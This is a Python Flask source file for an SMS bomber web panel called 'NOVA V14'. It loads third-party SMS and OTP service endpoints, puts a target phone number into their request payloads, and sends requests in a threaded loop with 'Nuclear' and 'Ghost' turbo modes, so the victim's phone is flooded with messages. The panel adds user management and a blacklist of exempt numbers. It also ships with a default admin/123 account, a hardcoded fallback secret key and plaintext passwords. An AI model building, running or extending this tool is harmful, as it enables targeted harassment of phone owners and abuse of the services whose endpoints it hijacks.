import json, threading, time, os, requests, psycopg2
from flask import Flask, request, jsonify, session, redirect, url_for, render_template_string
from functools import wraps
from datetime import datetime

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "v14_hypernova_final_2025")

# --- Database ---
DB_URL = os.environ.get("DATABASE_URL")

def get_db_connection():
    return psycopg2.connect(DB_URL, connect_timeout=5)

# --- Blacklist Helper ---
def is_blacklisted(phone):
    if not DB_URL: return False
    try:
        conn = get_db_connection()
        cur = conn.cursor()
        cur.execute("SELECT 1 FROM blacklist WHERE phone = %s", (phone,))
        res = cur.fetchone()
        cur.close(); conn.close()
        return res is not None
    except: return False

# --- State Management ---
user_states = {} 
active_admins = set()

def get_user_state(username):
    if username not in user_states:
        user_states[username] = {"is_running": False, "sent_count": 0, "logs": [], "start_time": None, "is_ghost": False}
    return user_states[username]

def init_db():
    if not DB_URL: return
    conn = None
    try:
        conn = get_db_connection()
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS users (id SERIAL PRIMARY KEY, username TEXT UNIQUE, password TEXT, role INTEGER DEFAULT 0, last_seen TIMESTAMP)''')
        cur.execute('''CREATE TABLE IF NOT EXISTS activity_logs (id SERIAL PRIMARY KEY, username TEXT, ip_address TEXT, login_time TIMESTAMP)''')
        cur.execute('''CREATE TABLE IF NOT EXISTS blacklist (id SERIAL PRIMARY KEY, phone TEXT UNIQUE, added_at TIMESTAMP)''')
        cur.execute("INSERT INTO users (username, password, role) VALUES ('admin', '123', 1) ON CONFLICT DO NOTHING")
        conn.commit(); cur.close()
    except Exception as e: print(f"DB Error: {e}")
    finally:
        if conn: conn.close()

init_db()

# --- Auth ---
def login_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'user' not in session: return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function

def admin_only(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if session.get('role') != 1: return "Access Denied", 403
        return f(*args, **kwargs)
    return decorated_function

# --- Engine ---
def worker(service, phone, session_obj, username):
    state = get_user_state(username)
    if not state["is_running"]: return
    try:
        url, method = service["url"], service.get("method", "POST").upper()
        p_str = json.dumps(service.get("data", {})).replace("{target}", phone)
        res = session_obj.request(method, url, json=json.loads(p_str), timeout=4)
        if res.status_code < 300: 
            state["sent_count"] += 1
            state["logs"].insert(0, f"⚡ {service.get('name','API')[:8]} OK")
            state["logs"] = state["logs"][:5]
    except: pass

def start_bombing_logic(targets, mode, username):
    state = get_user_state(username)
    try:
        with open('apidata.json', 'r') as f: services = json.load(f).get("sms", {}).get("91", [])
        delay = 0.03 if (mode == "Nuclear" or mode == "Ghost") else 0.4
        
        with requests.Session() as s:
            while state["is_running"]:
                for target in targets:
                    phone = target.strip()[-10:]
                    
                    if is_blacklisted(phone):
                        state["logs"].insert(0, f"🚫 {phone} BLOCKED")
                        state["logs"] = state["logs"][:5]
                        continue

                    for svc in services:
                        if not state["is_running"]: return
                        threading.Thread(target=worker, args=(svc, phone, s, username), daemon=True).start()
                        time.sleep(delay)
    except: state["is_running"] = False

# --- Extreme Cyber-Premium UI Styles ---
UI_CSS = '''
<style>
    @import url('https://fonts.googleapis.com/css2?family=Syncopate:wght@400;700&family=Plus+Jakarta+Sans:wght@300;400;600;800&family=JetBrains+Mono:wght@400;700&display=swap');
    
    :root {
        --primary: #00f2ff;
        --primary-dark: #0066ff;
        --secondary: #7000ff;
        --accent: #00ff95;
        --danger: #ff0055;
        --bg: #02040a;
        --surface: rgba(13, 17, 23, 0.7);
        --glass: rgba(255, 255, 255, 0.03);
        --border: rgba(255, 255, 255, 0.08);
        --text: #ffffff;
        --text-dim: #8b949e;
    }

    * { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
    
    body {
        background: var(--bg);
        color: var(--text);
        font-family: 'Plus Jakarta Sans', sans-serif;
        margin: 0;
        min-height: 100vh;
        overflow-x: hidden;
        position: relative;
    }

    /* Animated Mesh Background */
    body::before {
        content: '';
        position: fixed;
        top: 0; left: 0; width: 100%; height: 100%;
        background: 
            radial-gradient(circle at 0% 0%, rgba(0, 242, 255, 0.15) 0%, transparent 35%),
            radial-gradient(circle at 100% 100%, rgba(112, 0, 255, 0.15) 0%, transparent 35%),
            radial-gradient(circle at 50% 50%, rgba(2, 4, 10, 1) 0%, transparent 100%);
        z-index: -1;
        animation: meshMove 20s infinite alternate ease-in-out;
    }

    @keyframes meshMove {
        0% { transform: scale(1); }
        100% { transform: scale(1.2); }
    }

    .container {
        width: 100%;
        max-width: 450px;
        margin: 0 auto;
        padding: 20px;
        animation: slideUp 0.8s cubic-bezier(0.2, 0.8, 0.2, 1);
    }

    @keyframes slideUp {
        from { opacity: 0; transform: translateY(30px); }
        to { opacity: 1; transform: translateY(0); }
    }

    /* Cyber Card */
    .card {
        background: var(--surface);
        backdrop-filter: blur(20px);
        -webkit-backdrop-filter: blur(20px);
        border: 1px solid var(--border);
        border-radius: 32px;
        padding: 28px;
        margin-bottom: 24px;
        box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.5);
        position: relative;
        overflow: hidden;
    }

    .card::after {
        content: '';
        position: absolute;
        top: -50%; left: -50%; width: 200%; height: 200%;
        background: linear-gradient(45deg, transparent, rgba(255,255,255,0.03), transparent);
        transform: rotate(45deg);
        pointer-events: none;
    }

    h1 {
        font-family: 'Syncopate', sans-serif;
        font-size: 24px;
        font-weight: 700;
        letter-spacing: 4px;
        text-transform: uppercase;
        margin: 0 0 10px 0;
        background: linear-gradient(to right, var(--primary), var(--secondary));
        -webkit-background-clip: text;
        -webkit-text-fill-color: transparent;
        filter: drop-shadow(0 0 10px rgba(0, 242, 255, 0.3));
    }

    h2 {
        font-size: 14px;
        font-weight: 800;
        color: var(--text-dim);
        letter-spacing: 2px;
        text-transform: uppercase;
        margin-bottom: 24px;
        display: flex;
        align-items: center;
        gap: 10px;
    }

    h2::after {
        content: '';
        flex: 1;
        height: 1px;
        background: var(--border);
    }

    /* Premium Inputs */
    .input-wrapper {
        position: relative;
        margin-bottom: 20px;
    }

    input, select {
        width: 100%;
        background: rgba(0, 0, 0, 0.3);
        border: 1px solid var(--border);
        border-radius: 16px;
        padding: 18px 20px;
        color: #fff;
        font-size: 16px;
        font-weight: 600;
        transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
        outline: none;
    }

    input:focus, select:focus {
        border-color: var(--primary);
        background: rgba(0, 242, 255, 0.05);
        box-shadow: 0 0 20px rgba(0, 242, 255, 0.1);
    }

    /* Ultra Buttons */
    .btn {
        width: 100%;
        padding: 20px;
        border: none;
        border-radius: 20px;
        font-size: 14px;
        font-weight: 800;
        letter-spacing: 2px;
        text-transform: uppercase;
        cursor: pointer;
        transition: all 0.4s cubic-bezier(0.175, 0.885, 0.32, 1.275);
        position: relative;
        overflow: hidden;
    }

    .btn:active { transform: scale(0.95); }

    .btn-primary {
        background: linear-gradient(135deg, var(--primary), var(--primary-dark));
        color: #000;
        box-shadow: 0 15px 30px rgba(0, 242, 255, 0.2);
    }

    .btn-danger {
        background: rgba(255, 0, 85, 0.1);
        color: var(--danger);
        border: 1px solid rgba(255, 0, 85, 0.2);
    }

    .btn-ghost {
        background: linear-gradient(135deg, var(--secondary), #4000ff);
        color: white;
        box-shadow: 0 15px 30px rgba(112, 0, 255, 0.2);
    }

    /* Live Telemetry */
    .stat-row {
        display: flex;
        gap: 15px;
        margin-bottom: 20px;
    }

    .stat-box {
        flex: 1;
        background: rgba(255, 255, 255, 0.02);
        border: 1px solid var(--border);
        border-radius: 20px;
        padding: 20px;
        text-align: center;
    }

    .stat-val {
        font-family: 'Syncopate', sans-serif;
        font-size: 28px;
        font-weight: 700;
        color: var(--primary);
        margin-bottom: 5px;
    }

    .stat-lab {
        font-size: 10px;
        font-weight: 800;
        color: var(--text-dim);
        text-transform: uppercase;
        letter-spacing: 1px;
    }

    /* Progress System */
    .progress-track {
        height: 6px;
        background: rgba(255, 255, 255, 0.05);
        border-radius: 10px;
        margin: 25px 0;
        overflow: hidden;
        position: relative;
    }

    .progress-fill {
        height: 100%;
        width: 0%;
        background: linear-gradient(90deg, var(--primary), var(--secondary), var(--primary));
        background-size: 200% 100%;
        animation: gradientFlow 2s linear infinite;
        transition: width 0.6s ease;
        box-shadow: 0 0 15px var(--primary);
    }

    @keyframes gradientFlow {
        0% { background-position: 0% 50%; }
        100% { background-position: 200% 50%; }
    }

    /* Terminal */
    .terminal-container {
        background: #000;
        border-radius: 20px;
        padding: 15px;
        border: 1px solid var(--border);
        position: relative;
    }

    .terminal-header {
        display: flex;
        gap: 6px;
        margin-bottom: 12px;
        padding-bottom: 10px;
        border-bottom: 1px solid rgba(255,255,255,0.05);
    }

    .dot { width: 8px; height: 8px; border-radius: 50%; }
    .dot-r { background: #ff5f56; }
    .dot-y { background: #ffbd2e; }
    .dot-g { background: #27c93f; }

    .terminal-body {
        height: 140px;
        overflow-y: auto;
        font-family: 'JetBrains Mono', monospace;
        font-size: 12px;
        color: var(--accent);
    }

    .log-line {
        padding: 4px 0;
        opacity: 0;
        animation: logIn 0.4s forwards;
    }

    @keyframes logIn {
        to { opacity: 1; transform: translateX(5px); }
    }

    /* Header & Navigation */
    .nav {
        display: flex;
        justify-content: space-between;
        align-items: center;
        margin-bottom: 30px;
    }

    .user-pill {
        background: var(--glass);
        border: 1px solid var(--border);
        padding: 8px 16px;
        border-radius: 100px;
        font-size: 12px;
        font-weight: 700;
        color: var(--primary);
        display: flex;
        align-items: center;
        gap: 8px;
    }

    .pulse {
        width: 8px; height: 8px;
        background: var(--accent);
        border-radius: 50%;
        box-shadow: 0 0 10px var(--accent);
        animation: pulseAnim 1.5s infinite;
    }

    @keyframes pulseAnim {
        0% { transform: scale(1); opacity: 1; }
        100% { transform: scale(2.5); opacity: 0; }
    }

    /* Tables */
    .table-container {
        background: rgba(0,0,0,0.2);
        border-radius: 20px;
        overflow: hidden;
        border: 1px solid var(--border);
    }

    table { width: 100%; border-collapse: collapse; }
    th { text-align: left; padding: 15px; font-size: 11px; color: var(--text-dim); text-transform: uppercase; letter-spacing: 1px; border-bottom: 1px solid var(--border); }
    td { padding: 15px; font-size: 13px; border-bottom: 1px solid rgba(255,255,255,0.02); }

    .del-btn {
        color: var(--danger);
        background: none;
        border: none;
        font-weight: 800;
        font-size: 10px;
        letter-spacing: 1px;
        cursor: pointer;
    }
</style>
'''

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        data = request.json
        u, p = data.get('u'), data.get('p')
        conn = get_db_connection(); cur = conn.cursor()
        cur.execute("SELECT role FROM users WHERE username = %s AND password = %s", (u, p))
        user = cur.fetchone(); cur.close(); conn.close()
        if user:
            session['user'], session['role'] = u, user[0]
            ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
            conn = get_db_connection(); cur = conn.cursor()
            cur.execute("INSERT INTO activity_logs (username, ip_address, login_time) VALUES (%s, %s, %s)", (u, ip, datetime.now()))
            cur.execute("UPDATE users SET last_seen = %s WHERE username = %s", (datetime.now(), u))
            conn.commit(); cur.close(); conn.close()
            return jsonify({"role": user[0]})
        return "Failed", 401
    return render_template_string(f'''
    <html>
    <head>
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        {UI_CSS}
    </head>
    <body>
        <div class="container" style="display:flex; align-items:center; min-height:90vh;">
            <div class="card" style="width:100%; text-align:center; padding: 50px 30px;">
                <div style="margin-bottom: 40px;">
                    <div style="width: 80px; height: 80px; background: linear-gradient(135deg, var(--primary), var(--secondary)); border-radius: 24px; margin: 0 auto 20px; display: flex; align-items: center; justify-content: center; box-shadow: 0 20px 40px rgba(0, 242, 255, 0.3); transform: rotate(-10deg);">
                        <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="black" stroke-width="2.5"><path d="M12 2L2 7l10 5 10-5-10-5zM2 17l10 5 10-5M2 12l10 5 10-5"></path></svg>
                    </div>
                    <h1>NOVA V14</h1>
                    <p style="color: var(--text-dim); font-size: 12px; letter-spacing: 2px; font-weight: 700; text-transform: uppercase;">Secure Terminal Access</p>
                </div>
                <div class="input-wrapper">
                    <input id="u" placeholder="AGENT IDENTIFIER" autocomplete="off">
                </div>
                <div class="input-wrapper">
                    <input type="password" id="p" placeholder="ACCESS KEY">
                </div>
                <button class="btn btn-primary" onclick="doLogin()" style="margin-top: 10px;">
                    AUTHORIZE ACCESS
                </button>
            </div>
        </div>
        <script>
            async function doLogin(){{
                const u = document.getElementById("u").value;
                const p = document.getElementById("p").value;
                if(!u || !p) return;
                const btn = document.querySelector('.btn');
                btn.innerText = 'AUTHORIZING...';
                const r = await fetch("/login",{{
                    method:"POST",
                    headers:{{"Content-Type":"application/json"}},
                    body:JSON.stringify({{u, p}})
                }});
                if(r.ok){{
                    const d = await r.json();
                    location.href = d.role == 1 ? "/admin" : "/";
                }} else {{
                    alert("ACCESS DENIED: INVALID CREDENTIALS");
                    btn.innerText = 'AUTHORIZE ACCESS';
                }}
            }}
        </script>
    </body>
    </html>
    ''')

@app.route('/')
@login_required
def index():
    return render_template_string(f'''
    <html>
    <head>
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        {UI_CSS}
    </head>
    <body>
        <div class="container">
            <div class="nav">
                <div class="user-pill">
                    <div class="pulse"></div>
                    {session["user"]}
                </div>
                <a href="/logout" style="color: var(--danger); text-decoration: none; font-size: 11px; font-weight: 800; letter-spacing: 1px;">TERMINATE</a>
            </div>
            
            <div class="card">
                <h2>COMMAND CONSOLE</h2>
                <div class="input-wrapper">
                    <input id="target" type="tel" placeholder="TARGET PHONE NUMBER">
                </div>
                <div class="input-wrapper">
                    <select id="mode">
                        <option value="Normal">NORMAL PROTOCOL</option>
                        <option value="Nuclear">NUCLEAR TURBO</option>
                    </select>
                </div>
                <div style="display: grid; grid-template-columns: 1.5fr 1fr; gap: 15px;">
                    <button class="btn btn-primary" onclick="act('start')">LAUNCH</button>
                    <button class="btn btn-danger" onclick="act('stop')">ABORT</button>
                </div>
            </div>

            <div class="card">
                <h2>SYSTEM TELEMETRY</h2>
                <div class="stat-row">
                    <div class="stat-box">
                        <div class="stat-val" id="count">0</div>
                        <div class="stat-lab">PACKETS</div>
                    </div>
                    <div class="stat-box">
                        <div class="stat-val" id="status" style="font-size: 18px; padding-top: 8px;">IDLE</div>
                        <div class="stat-lab">STATUS</div>
                    </div>
                </div>
                <div class="progress-track">
                    <div class="progress-fill" id="pbar"></div>
                </div>
                <div class="terminal-container">
                    <div class="terminal-header">
                        <div class="dot dot-r"></div>
                        <div class="dot dot-y"></div>
                        <div class="dot dot-g"></div>
                    </div>
                    <div id="term" class="terminal-body"></div>
                </div>
            </div>
        </div>
        <script>
            function act(t){{
                const target = document.getElementById("target").value;
                const mode = document.getElementById("mode").value;
                fetch(`/control?type=${{t}}&targets=${{target}}&mode=${{mode}}`);
            }}
            
            setInterval(()=>{{
                fetch("/stats").then(r=>r.json()).then(d=>{{
                    document.getElementById("count").innerText = d.sent_count;
                    const statusEl = document.getElementById("status");
                    statusEl.innerText = d.is_running ? "ACTIVE" : "IDLE";
                    statusEl.style.color = d.is_running ? "var(--accent)" : "var(--text-dim)";
                    document.getElementById("pbar").style.width = Math.min(d.sent_count/2, 100) + "%";
                    document.getElementById("term").innerHTML = d.logs.map(l=>`<div class="log-line">> ${{l}}</div>`).join("");
                }})
            }}, 1000)
        </script>
    </body>
    </html>
    ''')

@app.route('/admin')
@login_required
@admin_only
def admin():
    return render_template_string(f'''
    <html>
    <head>
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        {UI_CSS}
    </head>
    <body>
        <div class="container">
            <div class="nav">
                <h1>ADMIN CORE</h1>
                <a href="/" class="user-pill" style="text-decoration:none">DASHBOARD</a>
            </div>

            <div class="card" style="border-color: var(--secondary);">
                <h2 style="color: var(--secondary);">GHOST PROTOCOL</h2>
                <div class="input-wrapper">
                    <input id="ghost_target" placeholder="TARGET NUMBER">
                </div>
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 15px;">
                    <button class="btn btn-ghost" onclick="actGhost('start')">INITIATE</button>
                    <button class="btn btn-danger" onclick="actGhost('stop')">TERMINATE</button>
                </div>
                <div class="terminal-container" style="margin-top: 20px; border-color: rgba(112, 0, 255, 0.2);">
                    <div id="ghost_term" class="terminal-body" style="color: var(--secondary); height: 100px;"></div>
                </div>
            </div>

            <div class="card">
                <h2>BLACKLIST</h2>
                <div style="display:flex; gap:10px; margin-bottom: 20px;">
                    <input id="bl_num" placeholder="PHONE NUMBER">
                    <button class="btn btn-primary" onclick="addBL()" style="width:70px; padding:0">+</button>
                </div>
                <div class="table-container" style="max-height:180px; overflow-y:auto;">
                    <table id="bl_table"></table>
                </div>
            </div>

            <div class="card">
                <h2>USER ACCESS</h2>
                <div style="display:grid; grid-template-columns: 1fr 1fr auto; gap:10px; margin-bottom: 20px;">
                    <input id="nu" placeholder="USER">
                    <input id="np" placeholder="PASS">
                    <button class="btn btn-primary" onclick="addU()" style="width:60px; padding:0">+</button>
                </div>
                <div class="table-container" style="max-height:180px; overflow-y:auto;">
                    <table id="ut"></table>
                </div>
            </div>
        </div>
        <script>
            function actGhost(t){{ fetch(`/control?type=${{t}}&targets=${{document.getElementById("ghost_target").value}}&mode=Ghost`) }}
            
            async function addBL() {{ 
                const val = document.getElementById("bl_num").value;
                if(!val) return;
                await fetch(`/admin/blacklist/add?p=${{val}}`); 
                document.getElementById("bl_num").value = "";
                load(); 
            }}
            async function delBL(p) {{ await fetch(`/admin/blacklist/del?p=${{p}}`); load(); }}
            async function addU() {{ 
                const u = document.getElementById("nu").value;
                const p = document.getElementById("np").value;
                if(!u || !p) return;
                await fetch(`/admin/add?u=${{u}}&p=${{p}}`); 
                document.getElementById("nu").value = "";
                document.getElementById("np").value = "";
                load(); 
            }}
            async function delU(u) {{ await fetch(`/admin/del?u=${{u}}`); load(); }}
            
            async function load() {{
                const br = await fetch("/admin/blacklist/list"); const b = await br.json();
                document.getElementById("bl_table").innerHTML = "<tr><th>PHONE</th><th>ACTION</th></tr>" + b.map(x=>`<tr><td>${{x}}</td><td><button class="del-btn" onclick="delBL('${{x}}')">REMOVE</button></td></tr>`).join("");
                
                const ur = await fetch("/admin/list"); const u = await ur.json();
                document.getElementById("ut").innerHTML = "<tr><th>USER</th><th>SEEN</th><th>ACTION</th></tr>" + u.map(x=>`<tr><td>${{x[0]}}</td><td>${{x[1]}}</td><td><button class="del-btn" onclick="delU('${{x[0]}}')">DELETE</button></td></tr>`).join("");
                
                const sr = await fetch("/stats"); const s = await sr.json();
                if(s.is_running && s.is_ghost) {{
                    document.getElementById("ghost_term").innerHTML = "<div style='color:#fff; font-weight:bold; margin-bottom:8px'>[GHOST ACTIVE]</div>" + s.logs.map(l=>`<div class="log-line">> ${{l}}</div>`).join("");
                }} else {{
                    document.getElementById("ghost_term").innerHTML = "<div style='color:var(--text-dim)'>GHOST SYSTEM STANDBY</div>";
                }}
            }}
            load(); setInterval(load, 2000);
        </script>
    </body>
    </html>
    ''')

# --- Control API Update ---
@app.route('/control')
@login_required
def control():
    u = session['user']; state = get_user_state(u)
    mode = request.args.get('mode')
    
    if request.args.get('type') == 'start':
        is_ghost = (mode == "Ghost")
        state.update({"is_running": True, "sent_count": 0, "logs": [], "is_ghost": is_ghost})
        threading.Thread(target=start_bombing_logic, args=(request.args.get('targets', '').split(','), mode, u), daemon=True).start()
    else:
        state["is_running"] = False
        state["is_ghost"] = False
    return "ok"

@app.route('/stats')
@login_required
def stats(): return jsonify(get_user_state(session['user']))

@app.route('/admin/blacklist/list')
@login_required
@admin_only
def list_blacklist():
    conn = get_db_connection(); cur = conn.cursor()
    cur.execute("SELECT phone FROM blacklist ORDER BY id DESC")
    res = [r[0] for r in cur.fetchall()]; cur.close(); conn.close()
    return jsonify(res)

@app.route('/admin/blacklist/add')
@login_required
@admin_only
def add_blacklist():
    p = request.args.get('p', '').strip()[-10:]
    if p:
        conn = get_db_connection(); cur = conn.cursor()
        cur.execute("INSERT INTO blacklist (phone, added_at) VALUES (%s, %s) ON CONFLICT DO NOTHING", (p, datetime.now()))
        conn.commit(); cur.close(); conn.close()
    return "ok"

@app.route('/admin/blacklist/del')
@login_required
@admin_only
def del_blacklist():
    p = request.args.get('p')
    conn = get_db_connection(); cur = conn.cursor()
    cur.execute("DELETE FROM blacklist WHERE phone = %s", (p,))
    conn.commit(); cur.close(); conn.close()
    return "ok"

@app.route('/admin/list')
@login_required
@admin_only
def list_users():
    conn = get_db_connection(); cur = conn.cursor()
    cur.execute("SELECT username, last_seen FROM users WHERE role = 0")
    res = [[r[0], r[1].strftime("%H:%M") if r[1] else "NONE"] for r in cur.fetchall()]
    cur.close(); conn.close()
    return jsonify(res)

@app.route('/admin/add')
@login_required
@admin_only
def add_user():
    conn = get_db_connection(); cur = conn.cursor()
    cur.execute("INSERT INTO users (username, password, role) VALUES (%s, %s, 0) ON CONFLICT DO NOTHING", (request.args.get('u'), request.args.get('p')))
    conn.commit(); cur.close(); conn.close()
    return "ok"

@app.route('/admin/del')
@login_required
@admin_only
def del_user():
    conn = get_db_connection(); cur = conn.cursor()
    cur.execute("DELETE FROM users WHERE username = %s AND role = 0", (request.args.get('u'),))
    conn.commit(); cur.close(); conn.close()
    return "ok"

@app.route('/logout')
def logout(): 
    active_admins.discard(session.get('user')); session.clear()
    return redirect('/login')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get("PORT", 10000)))
